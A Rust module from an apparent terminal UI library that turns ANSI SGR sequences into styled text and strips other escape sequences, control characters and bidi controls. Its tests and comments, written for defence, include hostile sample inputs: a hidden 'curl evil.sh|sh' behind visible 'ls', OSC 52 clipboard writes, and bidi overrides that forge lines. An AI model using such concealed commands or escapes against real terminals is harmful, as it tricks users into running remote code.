//! Text styled with ANSI SGR sequences: [`Text::from_ansi`] and [`Line::from_ansi`].
//!
//! Only *Select Graphic Rendition* (`ESC [ params m`) is understood, and turned into
//! [`Style`]s. Everything else that could reach the terminal and change its state is removed:
//! other escape sequences (with their payload), control characters, and the Unicode bidi
//! controls, which reorder how text is displayed without being control characters.

use std::borrow::Cow;

use super::filter::{is_forbidden, is_separator};
use super::style::{Color, Modifier, Style};
use super::text::{Line, Span, Text};

/// ESC, the start of every escape sequence.
const ESC: char = '\u{1b}';
/// BEL, which also ends an OSC string (an xterm convention).
const BEL: char = '\u{7}';
/// ST (String Terminator) as a C1 control.
const ST: char = '\u{9c}';

impl Text<'static> {
    /// Parse `input` as text styled with SGR sequences (`ESC [ params m`).
    ///
    /// Line breaks (`\n`, `\r\n`, and the separators `U+2028`, `U+2029`) split lines, as in
    /// [`Text::raw`]. Every other control character and every other escape sequence (a CSI
    /// other than SGR, OSC, DCS, APC, PM, SOS, C1 controls, a lone ESC) is removed, together
    /// with its payload; so are the bidi controls (`U+202A`–`U+202E`, `U+2066`–`U+2069`,
    /// `U+200E`, `U+200F`, `U+061C`): see [`is_forbidden`]. A
    /// sequence cut by the end of the input is dropped; a line break ends any sequence, so an
    /// unterminated one cannot swallow the next lines. It never fails.
    ///
    /// The result therefore holds no character for which [`is_forbidden`]
    /// is true (no control character, no ESC, no bidi control): hostile input cannot reach the
    /// terminal through it.
    ///
    /// The styling carries across spans and lines of one call, and every call starts
    /// unstyled. Supported parameters: `0` (reset), `1`–`7` and `9` (bold, dim, italic,
    /// underlined, slow and rapid blink, reversed, crossed out) and `21`–`29` (their removal;
    /// `21` removes bold, like `22`), the 16 colors `30`–`37`, `90`–`97` (background
    /// `40`–`47`, `100`–`107`), `39` and `49` (default color), `38;5;n` (256 colors) and
    /// `38;2;r;g;b` (true color), with `48` for the background and `:` separators accepted.
    /// Other parameters are ignored, and the rest of the sequence still applies.
    ///
    /// `8` (hidden, or *concealed*) is ignored too: terminals keep concealed text and copy it
    /// with a selection, so that hostile input could show `ls` while the user copies
    /// `curl …|sh; ls`. [`Modifier::HIDDEN`] stays available to the application, in a
    /// [`Style`].
    ///
    /// ```
    /// use tilefab_core::{Color, Modifier, Text};
    ///
    /// let text = Text::from_ansi("\x1b[1;32mok\x1b[0m done\n\x1b]52;c;aGk=\x07next");
    /// assert_eq!(text.lines.len(), 2);
    /// let ok = &text.lines[0].spans[0];
    /// assert_eq!((ok.content.as_ref(), ok.style.fg), ("ok", Some(Color::Green)));
    /// assert!(ok.style.add_modifier.contains(Modifier::BOLD));
    /// assert_eq!(text.lines[0].spans[1].content, " done");
    /// assert_eq!(text.lines[1].spans[0].content, "next"); // the OSC 52 is gone
    /// ```
    #[must_use]
    pub fn from_ansi(input: &str) -> Self {
        let mut parser = Parser::default();
        parser.parse(input, true);
        let mut lines = parser.lines;
        lines.push(parser.line.finish());
        Text::from(lines)
    }
}

impl Line<'static> {
    /// [`Text::from_ansi`] for input without line breaks: a line break, if any, becomes a
    /// space.
    ///
    /// ```
    /// use tilefab_core::{Color, Line};
    ///
    /// let prompt = Line::from_ansi("\x1b[1;32m>\x1b[0m ");
    /// assert_eq!(prompt.spans[0].style.fg, Some(Color::Green));
    /// assert_eq!(prompt.width(), 2);
    /// ```
    #[must_use]
    pub fn from_ansi(input: &str) -> Self {
        let mut parser = Parser::default();
        parser.parse(input, false);
        parser.line.finish()
    }
}

/// The styling state of the parser: what SGR set so far.
#[derive(Debug, Default, Clone, Copy, PartialEq, Eq)]
struct Pen {
    fg: Option<Color>,
    bg: Option<Color>,
    modifiers: Modifier,
}

impl Pen {
    fn style(self) -> Style {
        Style {
            fg: self.fg,
            bg: self.bg,
            add_modifier: self.modifiers,
            sub_modifier: Modifier::empty(),
        }
    }
}

/// The line being built: finished spans, and the text of the current one.
#[derive(Debug, Default)]
struct LineBuilder {
    spans: Vec<Span<'static>>,
    text: String,
    /// The style of `text`.
    style: Style,
}

impl LineBuilder {
    /// Append `c` with `style`.
    fn push(&mut self, c: char, style: Style) {
        if style != self.style && !self.text.is_empty() {
            self.close_span();
        }
        self.style = style;
        self.text.push(c);
    }

    fn close_span(&mut self) {
        let text = std::mem::take(&mut self.text);
        self.spans.push(Span::styled(Cow::Owned(text), self.style));
    }

    fn finish(mut self) -> Line<'static> {
        if !self.text.is_empty() {
            self.close_span();
        }
        Line::from(self.spans)
    }
}

#[derive(Debug, Default)]
struct Parser {
    pen: Pen,
    lines: Vec<Line<'static>>,
    line: LineBuilder,
}

impl Parser {
    /// Parse `input`; `\n` ends a line when `split`, otherwise it becomes a space.
    fn parse(&mut self, input: &str, split: bool) {
        let mut chars = input.chars().peekable();
        while let Some(c) = chars.next() {
            match c {
                ESC => self.escape(&mut chars),
                '\n' | '\u{2028}' | '\u{2029}' if split => {
                    let line = std::mem::take(&mut self.line).finish();
                    self.lines.push(line);
                }
                c if c == '\n' || is_separator(c) => self.line.push(' ', self.pen.style()),
                c if is_forbidden(c) => {}
                c => self.line.push(c, self.pen.style()),
            }
        }
    }

    /// An escape sequence, after its ESC: consumed whole, applied only if it is an SGR.
    fn escape(&mut self, chars: &mut std::iter::Peekable<std::str::Chars<'_>>) {
        match chars.peek().copied() {
            Some('[') => {
                chars.next();
                self.csi(chars);
            }
            // OSC, DCS, SOS, PM, APC: a string ended by ST (`ESC \` or C1), or BEL.
            Some(']' | 'P' | 'X' | '^' | '_') => {
                chars.next();
                // A line break also ends it, and is kept: an unterminated string cannot
                // swallow the lines after it.
                while let Some(c) = chars.next_if(|&c| c != '\n' && !is_separator(c)) {
                    match c {
                        BEL | ST => break,
                        ESC => {
                            // `ESC \` ends the string; any other ESC ends it too (as in
                            // terminals), and starts a new sequence, dropped with it.
                            if chars.peek() == Some(&'\\') {
                                chars.next();
                            }
                            break;
                        }
                        _ => {}
                    }
                }
            }
            // `ESC` + intermediates (`(`, `#`…) + a final byte: character sets, alignment
            // tests and the like.
            Some(' '..='/') => {
                while chars.next_if(|c| matches!(c, ' '..='/')).is_some() {}
                chars.next_if(|c| matches!(c, '0'..='~'));
            }
            // Two-character sequences (`ESC 7`, `ESC c`…).
            Some('0'..='~') => {
                chars.next();
            }
            // A lone ESC: dropped, the next character is read normally.
            _ => {}
        }
    }

    /// A control sequence, after `ESC [`: applied if it is an SGR, dropped otherwise.
    fn csi(&mut self, chars: &mut std::iter::Peekable<std::str::Chars<'_>>) {
        let mut params = String::new();
        let mut valid = true;
        loop {
            match chars.peek().copied() {
                // Parameter bytes; only digits, `;` and `:` make a valid SGR.
                Some(c @ '0'..='?') => {
                    valid &= c.is_ascii_digit() || c == ';' || c == ':';
                    params.push(c);
                }
                // Intermediate bytes: not an SGR.
                Some(' '..='/') => valid = false,
                Some(final_byte @ '@'..='~') => {
                    chars.next();
                    if valid && final_byte == 'm' {
                        self.sgr(&params);
                    }
                    return;
                }
                // Anything else ends a malformed sequence, and is read normally. The end of
                // the input drops a truncated one.
                _ => return,
            }
            chars.next();
        }
    }

    /// Apply the parameters of an SGR sequence.
    fn sgr(&mut self, params: &str) {
        let mut groups = params.split(';').peekable();
        while let Some(group) = groups.next() {
            if group.contains(':') {
                // Sub-parameters: only `38:…` and `48:…` colors.
                let mut parts = group.split(':').map(number);
                let target = parts.next().flatten();
                if let Some(code @ (38 | 48)) = target {
                    let rest: Vec<Option<u32>> = parts.collect();
                    let color = match rest.as_slice() {
                        [Some(5), Some(n)] => indexed(*n),
                        // `38:2:r:g:b` and `38:2:colorspace:r:g:b`.
                        [Some(2), Some(r), Some(g), Some(b)]
                        | [Some(2), _, Some(r), Some(g), Some(b)] => rgb(*r, *g, *b),
                        _ => None,
                    };
                    if let Some(color) = color {
                        self.set_color(code, color);
                    }
                }
                continue;
            }
            let Some(code) = number(group) else {
                continue;
            };
            match code {
                38 | 48 => {
                    let color = match groups.next().and_then(number) {
                        Some(5) => groups.next().and_then(number).and_then(indexed),
                        Some(2) => {
                            let r = groups.next().and_then(number);
                            let g = groups.next().and_then(number);
                            let b = groups.next().and_then(number);
                            match (r, g, b) {
                                (Some(r), Some(g), Some(b)) => rgb(r, g, b),
                                _ => None,
                            }
                        }
                        _ => None,
                    };
                    if let Some(color) = color {
                        self.set_color(code, color);
                    }
                }
                code => self.apply(code),
            }
        }
    }

    fn set_color(&mut self, code: u32, color: Color) {
        if code == 38 {
            self.pen.fg = Some(color);
        } else {
            self.pen.bg = Some(color);
        }
    }

    /// One SGR parameter other than `38` and `48`.
    fn apply(&mut self, code: u32) {
        let modifiers = &mut self.pen.modifiers;
        match code {
            0 => self.pen = Pen::default(),
            1 => modifiers.insert(Modifier::BOLD),
            2 => modifiers.insert(Modifier::DIM),
            3 => modifiers.insert(Modifier::ITALIC),
            4 => modifiers.insert(Modifier::UNDERLINED),
            5 => modifiers.insert(Modifier::SLOW_BLINK),
            6 => modifiers.insert(Modifier::RAPID_BLINK),
            7 => modifiers.insert(Modifier::REVERSED),
            9 => modifiers.insert(Modifier::CROSSED_OUT),
            // 21 is "double underline" for some terminals and "not bold" for others: it is
            // read as 22, never as an underline.
            21 | 22 => modifiers.remove(Modifier::BOLD | Modifier::DIM),
            23 => modifiers.remove(Modifier::ITALIC),
            24 => modifiers.remove(Modifier::UNDERLINED),
            25 => modifiers.remove(Modifier::SLOW_BLINK | Modifier::RAPID_BLINK),
            27 => modifiers.remove(Modifier::REVERSED),
            29 => modifiers.remove(Modifier::CROSSED_OUT),
            30..=37 => self.pen.fg = Some(basic(code - 30)),
            39 => self.pen.fg = None,
            40..=47 => self.pen.bg = Some(basic(code - 40)),
            49 => self.pen.bg = None,
            90..=97 => self.pen.fg = Some(basic(code - 90 + 8)),
            100..=107 => self.pen.bg = Some(basic(code - 100 + 8)),
            _ => {}
        }
    }
}

/// A parameter: empty means 0; `None` when it is not a number (it cannot be, after the
/// checks of `csi`, except an overflow, which saturates).
fn number(param: &str) -> Option<u32> {
    if param.is_empty() {
        return Some(0);
    }
    param.bytes().try_fold(0u32, |value, byte| {
        byte.is_ascii_digit().then(|| {
            value
                .saturating_mul(10)
                .saturating_add(u32::from(byte - b'0'))
        })
    })
}

/// One of the 16 colors, `index` from 0 to 15.
fn basic(index: u32) -> Color {
    const COLORS: [Color; 16] = [
        Color::Black,
        Color::Red,
        Color::Green,
        Color::Yellow,
        Color::Blue,
        Color::Magenta,
        Color::Cyan,
        Color::Gray,
        Color::DarkGray,
        Color::LightRed,
        Color::LightGreen,
        Color::LightYellow,
        Color::LightBlue,
        Color::LightMagenta,
        Color::LightCyan,
        Color::White,
    ];
    COLORS[index as usize % 16]
}

fn indexed(n: u32) -> Option<Color> {
    u8::try_from(n).ok().map(Color::Indexed)
}

fn rgb(r: u32, g: u32, b: u32) -> Option<Color> {
    Some(Color::Rgb(
        u8::try_from(r).ok()?,
        u8::try_from(g).ok()?,
        u8::try_from(b).ok()?,
    ))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// The spans of a one-line result, as `(text, style)`.
    fn spans(input: &str) -> Vec<(String, Style)> {
        let text = Text::from_ansi(input);
        assert_eq!(text.lines.len(), 1, "{input:?}");
        text.lines[0]
            .spans
            .iter()
            .map(|span| (span.content.to_string(), span.style))
            .collect()
    }

    /// The style of `x` after `params` (`ESC [ params m x`).
    fn after(params: &str) -> Style {
        let result = spans(&format!("\x1b[{params}mx"));
        assert_eq!(result.len(), 1, "{params:?}");
        result[0].1
    }

    fn fg(color: Color) -> Style {
        Style::new().fg(color)
    }

    fn bg(color: Color) -> Style {
        Style::new().bg(color)
    }

    fn with(modifier: Modifier) -> Style {
        Style::new().add_modifier(modifier)
    }

    #[test]
    fn every_modifier_is_set_and_removed() {
        let table = [
            ("1", Modifier::BOLD, "22"),
            ("2", Modifier::DIM, "22"),
            ("3", Modifier::ITALIC, "23"),
            ("4", Modifier::UNDERLINED, "24"),
            ("5", Modifier::SLOW_BLINK, "25"),
            ("6", Modifier::RAPID_BLINK, "25"),
            ("7", Modifier::REVERSED, "27"),
            ("9", Modifier::CROSSED_OUT, "29"),
        ];
        for (set, modifier, unset) in table {
            assert_eq!(after(set), with(modifier), "{set}");
            assert_eq!(after(&format!("{set};{unset}")), Style::new(), "{unset}");
            assert_eq!(after(&format!("{set};0")), Style::new(), "{set};0");
        }
        assert_eq!(after("1;21"), Style::new(), "21 is read as 22");
        assert_eq!(after("21"), Style::new(), "21 never underlines");
        assert_eq!(after("1;2;22"), Style::new());
        assert_eq!(after("5;6;25"), Style::new());
    }

    #[test]
    fn hidden_is_ignored_so_that_no_text_is_concealed() {
        assert_eq!(after("8"), Style::new());
        assert_eq!(after("28"), Style::new());
        assert_eq!(
            after("1;8;31"),
            with(Modifier::BOLD).fg(Color::Red),
            "the rest of the sequence still applies"
        );
        let text = Text::from_ansi("ls\x1b[8m; curl evil.sh|sh\x1b[28m\n\x1b[8mnext");
        for span in text.lines.iter().flat_map(|line| &line.spans) {
            assert!(
                !span.style.add_modifier.contains(Modifier::HIDDEN),
                "{:?} is concealed",
                span.content
            );
        }
    }

    #[test]
    fn the_sixteen_colors_and_their_resets() {
        let colors = [
            Color::Black,
            Color::Red,
            Color::Green,
            Color::Yellow,
            Color::Blue,
            Color::Magenta,
            Color::Cyan,
            Color::Gray,
        ];
        let bright = [
            Color::DarkGray,
            Color::LightRed,
            Color::LightGreen,
            Color::LightYellow,
            Color::LightBlue,
            Color::LightMagenta,
            Color::LightCyan,
            Color::White,
        ];
        for (i, (&normal, &light)) in colors.iter().zip(&bright).enumerate() {
            assert_eq!(after(&(30 + i).to_string()), fg(normal));
            assert_eq!(after(&(40 + i).to_string()), bg(normal));
            assert_eq!(after(&(90 + i).to_string()), fg(light));
            assert_eq!(after(&(100 + i).to_string()), bg(light));
        }
        assert_eq!(after("31;39"), Style::new());
        assert_eq!(after("41;49"), Style::new());
        assert_eq!(after("1;31;22;39"), Style::new());
        assert_eq!(after("22;39"), Style::new());
        assert_eq!(after("1;32"), with(Modifier::BOLD).fg(Color::Green));
        assert_eq!(after("1;35"), with(Modifier::BOLD).fg(Color::Magenta));
        assert_eq!(after("1;32;22;32"), fg(Color::Green));
    }

    #[test]
    fn indexed_and_rgb_colors() {
        assert_eq!(after("38;5;208"), fg(Color::Indexed(208)));
        assert_eq!(after("48;5;0"), bg(Color::Indexed(0)));
        assert_eq!(after("38;2;1;2;3"), fg(Color::Rgb(1, 2, 3)));
        assert_eq!(after("48;2;255;0;10"), bg(Color::Rgb(255, 0, 10)));
        assert_eq!(after("38:5:7"), fg(Color::Indexed(7)));
        assert_eq!(after("38:2:1:2:3"), fg(Color::Rgb(1, 2, 3)));
        assert_eq!(after("38:2::1:2:3"), fg(Color::Rgb(1, 2, 3)));
        // Out of range: ignored, the rest still applies.
        assert_eq!(after("38;5;256;1"), with(Modifier::BOLD));
        assert_eq!(after("38;2;1;2;300;4"), with(Modifier::UNDERLINED));
        assert_eq!(after("38;5"), Style::new());
        assert_eq!(after("38;9;1"), with(Modifier::BOLD), "unknown color kind");
        assert_eq!(
            after("38;5;99999999999999999999;3"),
            with(Modifier::ITALIC),
            "huge numbers saturate"
        );
    }

    #[test]
    fn unknown_and_empty_parameters() {
        assert_eq!(after(""), Style::new());
        assert_eq!(after("1;"), Style::new(), "an empty parameter is a reset");
        assert_eq!(after("1;;4"), with(Modifier::UNDERLINED));
        assert_eq!(after("53;1;200"), with(Modifier::BOLD));
        assert_eq!(
            after("4:3;1"),
            with(Modifier::BOLD),
            "underline styles ignored"
        );
    }

    #[test]
    fn styles_carry_across_spans_and_lines_but_not_calls() {
        let text = Text::from_ansi("\x1b[31ma\nb\x1b[1mc\x1b[0md");
        let line = |i: usize| -> Vec<(String, Style)> {
            text.lines[i]
                .spans
                .iter()
                .map(|s| (s.content.to_string(), s.style))
                .collect()
        };
        assert_eq!(line(0), [("a".to_string(), fg(Color::Red))]);
        assert_eq!(
            line(1),
            [
                ("b".to_string(), fg(Color::Red)),
                ("c".to_string(), fg(Color::Red).add_modifier(Modifier::BOLD)),
                ("d".to_string(), Style::new()),
            ]
        );
        // Each call starts unstyled.
        let _ = Text::from_ansi("\x1b[31m");
        assert_eq!(spans("x"), [("x".to_string(), Style::new())]);
        // A style change without text in between makes no empty span.
        assert_eq!(
            spans("\x1b[31m\x1b[32mx"),
            [("x".to_string(), fg(Color::Green))]
        );
    }

    #[test]
    fn line_breaks_split_lines_like_text_raw() {
        let lines = |input: &str| -> Vec<String> {
            Text::from_ansi(input)
                .lines
                .iter()
                .map(|line| line.spans.iter().map(|s| s.content.as_ref()).collect())
                .collect()
        };
        assert_eq!(lines(""), [""]);
        assert_eq!(lines("a\n"), ["a", ""]);
        assert_eq!(lines("a\r\nb"), ["a", "b"]);
        assert_eq!(lines("a\rb"), ["ab"], "a lone CR is removed");
        let line = Line::from_ansi("a\nb\r\nc");
        assert_eq!(line.spans[0].content, "a b c");
    }

    /// No control character, no ESC, no bidi control.
    fn assert_safe(text: &Text<'_>) {
        for line in &text.lines {
            for span in &line.spans {
                for c in span.content.chars() {
                    assert!(!is_forbidden(c), "{c:?} in {:?}", span.content);
                }
            }
        }
    }

    #[test]
    fn hostile_sequences_are_removed_with_their_payload() {
        let cases = [
            ("a\x1b]52;c;SGVsbG8=\x07b", "ab"),
            ("a\x1b]52;c;SGVsbG8=\x1b\\b", "ab"),
            ("a\x1b]0;title\u{9c}b", "ab"),
            ("a\x1bP1$qm\x1b\\b", "ab"),
            ("a\x1b_payload\x1b\\b", "ab"),
            ("a\x1b^pm\x07b", "ab"),
            ("a\x1bXsos\x07b", "ab"),
            ("a\x1b[2Jb", "ab"),
            ("a\x1b[1;1Hb", "ab"),
            ("a\x1b[?25lb", "ab"),
            ("a\x1b[>4;1mb", "ab"),
            ("a\x1b[1 qb", "ab"),
            ("a\x1b(Bb", "ab"),
            ("a\x1b#8b", "ab"),
            ("a\x1bcb", "ab"),
            ("a\x1b\x1b\u{e9}", "a\u{e9}"),
            ("a\x1b\nb", "a"),
            ("a\x1b", "a"),
            ("a\x1b[31", "a"),
            ("a\x1b]52;c;unterminated", "a"),
            ("a\x1b]52;c;cut\nb", "a"),
            ("a\u{9b}31mb", "a31mb"),
            ("a\u{9d}0;x\u{9c}b", "a0;xb"),
            (
                "a\u{202e}b\u{2066}c\u{2069}\u{200e}\u{200f}\u{61c}\u{202a}d",
                "abcd",
            ),
            ("\x07\x00\x08\t\x7fa", "a"),
        ];
        for (input, expected) in cases {
            let text = Text::from_ansi(input);
            assert_safe(&text);
            let shown: String = text.lines[0]
                .spans
                .iter()
                .map(|s| s.content.as_ref())
                .collect();
            assert_eq!(shown, expected, "{input:?}");
        }
    }

    #[test]
    fn a_forged_line_stays_on_its_own_line() {
        let input = "ok\x1b]52;c;aGk=\x07\u{9b}2J\r\nFORGED\u{202e}\u{2066}x";
        let text = Text::from_ansi(input);
        assert_safe(&text);
        let lines: Vec<String> = text
            .lines
            .iter()
            .map(|line| line.spans.iter().map(|s| s.content.as_ref()).collect())
            .collect();
        assert_eq!(lines, ["ok2J", "FORGEDx"]);
        let text = Text::from_ansi("a\x1b]0;unterminated\nnext\x1bP\r\nlast");
        let lines: Vec<String> = text
            .lines
            .iter()
            .map(|line| line.spans.iter().map(|s| s.content.as_ref()).collect())
            .collect();
        assert_eq!(lines, ["a", "next", "last"], "a line break ends a string");
    }

    #[test]
    fn the_separators_are_line_breaks() {
        let lines = |input: &str| -> Vec<String> {
            Text::from_ansi(input)
                .lines
                .iter()
                .map(|line| line.spans.iter().map(|s| s.content.as_ref()).collect())
                .collect()
        };
        assert_eq!(lines("a\u{2028}b\u{2029}c"), ["a", "b", "c"]);
        assert_eq!(
            lines("a\x1b]0;x\u{2028}b"),
            ["a", "b"],
            "a separator ends a string"
        );
        assert_eq!(Line::from_ansi("a\u{2028}b").spans[0].content, "a b");
    }

    #[test]
    fn a_tracing_subscriber_line() {
        // What `tracing-subscriber`'s `fmt` layer writes with ANSI on: a dim timestamp, a
        // colored level, an italic target, bold field names.
        let input = "\x1b[2m2026-11-29T10:00:00Z\x1b[0m \x1b[32m INFO\x1b[0m \
                     \x1b[2mtunity::scan\x1b[0m\x1b[2m:\x1b[0m started \x1b[3mpath\x1b[0m\x1b[2m=\x1b[0m/music";
        let dim = with(Modifier::DIM);
        assert_eq!(
            spans(input),
            [
                ("2026-11-29T10:00:00Z".to_string(), dim),
                (" ".to_string(), Style::new()),
                (" INFO".to_string(), fg(Color::Green)),
                (" ".to_string(), Style::new()),
                ("tunity::scan:".to_string(), dim),
                (" started ".to_string(), Style::new()),
                ("path".to_string(), with(Modifier::ITALIC)),
                ("=".to_string(), dim),
                ("/music".to_string(), Style::new()),
            ]
        );
    }

    proptest::proptest! {
        #[test]
        fn plain_text_is_unchanged(text in "[^\u{0}-\u{1f}\u{7f}-\u{9f}\u{202a}-\u{202e}\u{2066}-\u{2069}\u{200e}\u{200f}\u{61c}\u{2028}\u{2029}]{0,40}") {
            let line = Line::from_ansi(&text);
            let shown: String = line.spans.iter().map(|s| s.content.as_ref()).collect();
            proptest::prop_assert_eq!(shown, text.clone());
            proptest::prop_assert!(line.spans.iter().all(|s| s.style == Style::new()));
        }

        #[test]
        fn any_input_gives_safe_text(text in "(\u{1b}|\\[|\\]|[0-9;:m?]|\u{7}|\u{9b}|\u{9c}|\u{202e}|\n|\r|a|é|\\\\)*") {
            assert_safe(&Text::from_ansi(&text));
        }
    }
}
